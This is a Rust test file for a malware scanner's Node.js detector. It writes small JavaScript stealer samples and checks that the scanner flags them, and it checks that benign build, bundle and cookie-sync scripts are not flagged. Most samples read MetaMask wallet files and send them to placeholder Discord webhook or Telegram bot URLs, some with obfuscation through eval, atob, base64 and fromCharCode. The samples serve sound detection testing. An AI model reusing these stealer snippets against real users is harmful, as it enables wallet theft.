// Copyright 2026 Florin Pricopie
// SPDX-License-Identifier: Apache-2.0
use super::*;

#[test]
fn detects_nodejs_sensitive_data_exfiltration_patterns() {
    let temp_dir = tempdir().expect("temporary directory");
    let sample_path = temp_dir.path().join("stealer.js");
    let mut config = AppConfig::default();
    config.yara.enabled = false;

    fs::write(
        &sample_path,
        r#"
            const fs = require("fs");
            const https = require("https");
            const path = require("path");
            const walletPath = path.join(process.env.APPDATA, "MetaMask", "Local Extension Settings", "leveldb");
            const walletData = fs.readFileSync(path.join(walletPath, "000003.log"));
            https.request("https://discord.com/api/webhooks/123/abc").end(walletData);
        "#,
    )
    .expect("write nodejs sample");

    let report = scan_file_with_iocs_and_config(&sample_path, None, &config).expect("scan report");

    assert!(report.findings.iter().any(|finding| {
        finding.id == "script_nodejs_sensitive_data_exfiltration"
            && finding.reason.contains("fs module")
            && finding.reason.contains("MetaMask")
            && finding.reason.contains("Discord webhook")
            && finding.reason.contains("environment, target, exfiltration")
    }));
    assert_eq!(report.total_score, 30);
    assert_eq!(report.verdict, Verdict::LowRisk);
}

#[test]
fn detects_obfuscated_nodejs_sensitive_data_exfiltration_patterns() {
    let temp_dir = tempdir().expect("temporary directory");
    let sample_path = temp_dir.path().join("obfuscated_stealer.js");
    let mut config = AppConfig::default();
    config.yara.enabled = false;

    fs::write(
        &sample_path,
        r#"
            const storage = require(`${'f'}s`);
            const transport = require(['h', 't', 't', 'p', 's'].join(''));
            const walletName = "meta" + "mask";
            const settingsRoot = "local extension " + "settings";
            const appData = process.env.APPDATA;
            const stage = eval(atob("Y29uc3Qgc3RvcmUgPSByZXF1aXJlKCdmcycpOw=="));
            const walletPath = `${appData}/${walletName}/${settingsRoot}/leveldb`;
            transport.request("https://discord.com/api/webhooks/123/abc").end(storage.readFileSync(walletPath));
        "#,
    )
    .expect("write obfuscated nodejs sample");

    let report = scan_file_with_iocs_and_config(&sample_path, None, &config).expect("scan report");

    assert!(report.findings.iter().any(|finding| {
        finding.id == "script_nodejs_sensitive_data_exfiltration"
            && finding.reason.contains("weighted Node.js stealer score")
            && finding.reason.contains("MetaMask")
            && finding.reason.contains("Discord webhook")
            && finding.reason.contains("eval()")
            && finding.reason.contains("atob()")
    }));
}

#[test]
fn includes_high_entropy_literal_bonus_in_nodejs_reasoning() {
    let temp_dir = tempdir().expect("temporary directory");
    let sample_path = temp_dir.path().join("entropy_stealer.js");
    let mut config = AppConfig::default();
    config.yara.enabled = false;

    fs::write(
        &sample_path,
        r#"
            const fs = require("fs");
            const https = require("https");
            const packed = "dGhpcy1sb29rcy1saWtlLWEtcGF5bG9hZC1ibG9iLXdpdGgtdmFyaWVkLWNoYXJzLz0rMDEyMzQ1Njc4OUFCQ0RFRg==";
            const wallet = "MetaMask";
            const root = "Local Extension Settings";
            const walletPath = `${process.env.APPDATA}/${wallet}/${root}/leveldb`;
            eval(packed.slice(0, 12));
            https.request("https://discord.com/api/webhooks/123/abc").end(fs.readFileSync(walletPath));
        "#,
    )
    .expect("write entropy nodejs sample");

    let report = scan_file_with_iocs_and_config(&sample_path, None, &config).expect("scan report");

    assert!(report.findings.iter().any(|finding| {
        finding.id == "script_nodejs_sensitive_data_exfiltration"
            && finding.reason.contains("eval()")
            && finding.reason.contains("chars (")
    }));
}

#[test]
fn detects_es_module_and_buffer_based_nodejs_exfiltration_patterns() {
    let temp_dir = tempdir().expect("temporary directory");
    let sample_path = temp_dir.path().join("esm_stealer.js");
    let mut config = AppConfig::default();
    config.yara.enabled = false;

    fs::write(
        &sample_path,
        r#"
            import { readFileSync } from `${'node:'}fs`;
            import transport from "https";
            const wallet = "meta" + "mask";
            const root = Buffer.from("TG9jYWwgRXh0ZW5zaW9uIFNldHRpbmdz", "base64").toString("utf8");
            const data = readFileSync(`${process.env.APPDATA}/${wallet}/${root}/leveldb/000001.log`);
            transport.request("https://api.telegram.org/bot123/sendDocument").end(data);
        "#,
    )
    .expect("write esm nodejs sample");

    let report = scan_file_with_iocs_and_config(&sample_path, None, &config).expect("scan report");

    assert!(report.findings.iter().any(|finding| {
        finding.id == "script_nodejs_sensitive_data_exfiltration"
            && finding.reason.contains("MetaMask")
            && finding.reason.contains("Local Extension Settings")
            && finding.reason.contains("Telegram API")
    }));
    let stealer = report
        .findings
        .iter()
        .find(|finding| finding.id == "script_nodejs_sensitive_data_exfiltration")
        .expect("nodejs exfiltration finding");
    let details = stealer
        .evidence
        .iter()
        .flat_map(|evidence| evidence.details.iter())
        .map(|detail| (detail.key.as_str(), detail.value.as_str()))
        .collect::<Vec<_>>();
    assert!(
        details
            .iter()
            .any(|(key, value)| { *key == "derived_literals" && value.contains("metamask") })
    );
    assert!(details.iter().any(|(key, value)| {
        *key == "decoded_segments" && value.contains("local extension settings")
    }));
}

#[test]
fn detects_string_from_char_code_based_nodejs_targets() {
    let temp_dir = tempdir().expect("temporary directory");
    let sample_path = temp_dir.path().join("charcode_stealer.js");
    let mut config = AppConfig::default();
    config.yara.enabled = false;

    fs::write(
        &sample_path,
        r#"
            const fs = require("fs");
            const https = require("https");
            const wallet = String.fromCharCode(109,101,116,97,109,97,115,107);
            const root = "Local Extension Settings";
            const path = `${process.env.APPDATA}/${wallet}/${root}/leveldb`;
            https.request("https://discord.com/api/webhooks/123/abc").end(fs.readFileSync(path));
        "#,
    )
    .expect("write charcode nodejs sample");

    let report = scan_file_with_iocs_and_config(&sample_path, None, &config).expect("scan report");

    assert!(report.findings.iter().any(|finding| {
        finding.id == "script_nodejs_sensitive_data_exfiltration"
            && finding.reason.contains("MetaMask")
            && finding.reason.contains("Discord webhook")
    }));
}

#[test]
fn detects_static_target_segments_inside_dynamic_template_literals() {
    let temp_dir = tempdir().expect("temporary directory");
    let sample_path = temp_dir.path().join("template_path_stealer.js");
    let mut config = AppConfig::default();
    config.yara.enabled = false;

    fs::write(
        &sample_path,
        r#"
            const fs = require("fs");
            const https = require("https");
            const profile = process.env.USERPROFILE;
            const extensionId = "nkbihfbeogaeaoehlefnkodbefgpgknn";
            const walletPath = `${profile}/AppData/Roaming/MetaMask/${extensionId}/Local Extension Settings/leveldb`;
            https.request("https://discord.com/api/webhooks/123/abc").end(fs.readFileSync(walletPath));
        "#,
    )
    .expect("write dynamic template nodejs sample");

    let report = scan_file_with_iocs_and_config(&sample_path, None, &config).expect("scan report");

    assert!(report.findings.iter().any(|finding| {
        finding.id == "script_nodejs_sensitive_data_exfiltration"
            && finding.reason.contains("MetaMask")
            && finding.reason.contains("Local Extension Settings")
            && finding.reason.contains("Discord webhook")
    }));
}

#[test]
fn does_not_flag_benign_nodejs_utility_scripts_as_sensitive_exfiltration() {
    let temp_dir = tempdir().expect("temporary directory");
    let sample_path = temp_dir.path().join("build.js");
    let mut config = AppConfig::default();
    config.yara.enabled = false;

    fs::write(
        &sample_path,
        r#"
            const fs = require("fs");
            const path = require("path");
            const contents = fs.readFileSync(path.join(process.cwd(), "package.json"), "utf8");
            console.log(contents.length);
        "#,
    )
    .expect("write nodejs utility sample");

    let report = scan_file_with_iocs_and_config(&sample_path, None, &config).expect("scan report");

    assert!(
        !report
            .findings
            .iter()
            .any(|finding| finding.detector == "script.nodejs")
    );
}

#[test]
fn does_not_flag_eval_and_high_entropy_without_targets_or_exfiltration() {
    let temp_dir = tempdir().expect("temporary directory");
    let sample_path = temp_dir.path().join("bundle.js");
    let mut config = AppConfig::default();
    config.yara.enabled = false;

    fs::write(
        &sample_path,
        r#"
            const packed = "dGhpcy1sb29rcy1saWtlLWEtcGF5bG9hZC1ibG9iLXdpdGgtdmFyaWVkLWNoYXJzLz0rMDEyMzQ1Njc4OUFCQ0RFRg==";
            eval("console.log('warm cache')");
            module.exports = function () {
                return packed.length;
            };
        "#,
    )
    .expect("write benign bundle sample");

    let report = scan_file_with_iocs_and_config(&sample_path, None, &config).expect("scan report");

    assert!(
        !report
            .findings
            .iter()
            .any(|finding| finding.detector == "script.nodejs")
    );
}

#[test]
fn does_not_flag_common_cookie_sync_logic_as_wallet_exfiltration() {
    let temp_dir = tempdir().expect("temporary directory");
    let sample_path = temp_dir.path().join("cookie_sync.js");
    let mut config = AppConfig::default();
    config.yara.enabled = false;

    fs::write(
        &sample_path,
        r#"
            const fs = require("fs");
            const path = require("path");
            const cookiesPath = path.join(process.cwd(), "cookies.txt");
            const cookies = fs.readFileSync(cookiesPath, "utf8");

            fetch("https://api.example.com/sync", {
                method: "POST",
                body: JSON.stringify({ cookiesLength: cookies.length }),
            });
        "#,
    )
    .expect("write benign cookie sync sample");

    let report = scan_file_with_iocs_and_config(&sample_path, None, &config).expect("scan report");

    assert!(
        !report
            .findings
            .iter()
            .any(|finding| finding.detector == "script.nodejs")
    );
}
